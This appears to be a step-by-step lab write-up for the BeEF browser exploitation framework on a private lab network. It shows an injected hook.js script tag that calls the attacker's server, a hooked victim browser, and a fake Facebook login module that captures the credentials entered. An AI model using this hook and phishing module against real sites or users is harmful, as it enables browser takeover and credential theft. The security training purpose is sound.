# Project — BeEF Hooking Lab (Step-by-step)
---

## Summary
Installed Apache → created and hosted `index.html` → installed and launched BeEF → added BeEF hook to `index.html` → opened the page in victim browser → observed hooked browser in BeEF UI → executed a social-engineering module (fake FB login).

---

## Lab Notes: environment
- Attacker VM IP used in this log: `10.161.248.133` (use your lab IP instead)

---

# Step-by-step log

### Step 1 — Install Apache2 (web server)
**Command(s) run:**
```bash
sudo apt update
sudo apt install -y apache2
sudo systemctl enable --now apache2
sudo systemctl status apache2
```

 Apache2 service started and serving files from `/var/www/html`.
![1](https://github.com/user-attachments/assets/062c5ef1-5c77-463e-9434-34f0687f2053)
![2](https://github.com/user-attachments/assets/03e044e7-05fe-4c33-9f65-612808979878)

**next:** copied `index.html` to `/var/www/html/index.html` and adjusted file ownership so Apache could serve it.

```bash
sudo cp index.html /var/www/html/index.html
sudo chown www-data:www-data /var/www/html/index.html
# Verify from attacker host
curl -I http://10.161.248.133/
```
![3](https://github.com/user-attachments/assets/24ad3767-2efc-4ecc-a59b-21d94483e188)

---

### Step 2 — Create `index.html`
**What I created:** A dark-themed landing page named `index.html` (this page will later include the BeEF hook). The initial test page simply confirmed Apache serving HTML correctly.

**File placed at:** `/var/www/html/index.html`

**Command(s) run:**
```bash
# (on attacker)
sudo nano /var/www/html/index.html
# paste HTML content and save
sudo chown www-data:www-data /var/www/html/index.html
```

Accessing `http://10.161.248.133/` from the victim browser shows the web page.

![4](https://github.com/user-attachments/assets/bd709cce-eb66-47b3-9b56-6bd9deede1ef)

---

### Step 3 — Install BeEF (Browser Exploitation Framework)
**Commands used (from source):**
```bash
sudo apt install beef-xss
```
![IMG-20250913-WA0014](https://github.com/user-attachments/assets/2cb4a34a-6795-44c9-b5ec-9aaefd5e35d6)

---

### Step 4 — Start BeEF and verify UI
**Commands run (from BeEF folder):**
```bash
# start beef (run as non-root user preferred)
beef-xss
```

BeEF started; I opened the control panel in a browser at `http://10.161.248.133:3000/ui/panel` and saw the UI load.
**Notes:** Default credentials may be `beef:beef`—if prompted log in and then change the password in config.
![6](https://github.com/user-attachments/assets/64e3704b-652a-4f27-8a24-cbfc714407ce)

---

### Step 5 — Add BeEF hook to `index.html`
Inserted the BeEF hook `<script src="http://10.161.248.133:3000/hook.js"></script>` into `/var/www/html/index.html` before `</body>`.


```html
<!-- BeEF hook (replace host:port with your BeEF server) -->
<script src="http://10.161.248.133:3000/hook.js"></script>
</body>
</html>
```

**Commands run:**
```bash
sudo nano /var/www/html/index.html
# paste hook and save
sudo chown www-data:www-data /var/www/html/index.html
```

![3 1](https://github.com/user-attachments/assets/941054e1-a860-426e-98f2-89e74b1374c4)

---

### Step 6 — Open the landing page from victim browser (trigger hook)
**Action:** On the victim machine/browser, visited `http://10.161.248.133/` (the landing page with hook).

![4](https://github.com/user-attachments/assets/32341f47-10b1-4ae5-a022-728f4d982a6a)


The victim browser downloads `hook.js` and BeEF registers the hooked browser.

 The BeEF UI updated with an Online Browser entry under **Hooked Browsers**.

![7](https://github.com/user-attachments/assets/df9f8cd6-8087-46e6-af8f-9bf0f684010b)

---

### Step 7 — Run a BeEF module: fake Facebook login (social-engineering)
From the BeEF control panel -> Modules -> Social Engineering -> choose "Facebook Login" (or similar) and execute it against the hooked browser.
![6](https://github.com/user-attachments/assets/2ebbf113-44c7-4835-a05f-130205b5b7aa)

The hooked browser sees a popup that mimics Facebook login and may enter credentials (demonstration only) which are then shown in BeEF module output.
![IMG-20250913-WA0012](https://github.com/user-attachments/assets/435dcb37-a892-494e-8a9c-83e5f35d63a4)

**Important:** Do not capture or use real accounts — this was a lab demonstration using test data.
![IMG-20250913-WA0010](https://github.com/user-attachments/assets/190b39c5-5d90-4505-acf8-ba72536a072b)

---

### Step 8 — Clean up (recommended)
After the demo, stop BeEF and Apache, and remove any test pages or logs if necessary for your environment.

```bash
# stop services
sudo systemctl stop apache2
# stop beef by terminating process or ctrl-c in the terminal where it runs
```
![IMG-20250913-WA0008](https://github.com/user-attachments/assets/33461a6b-b1fc-43e1-be67-4c7a7b463e4a)
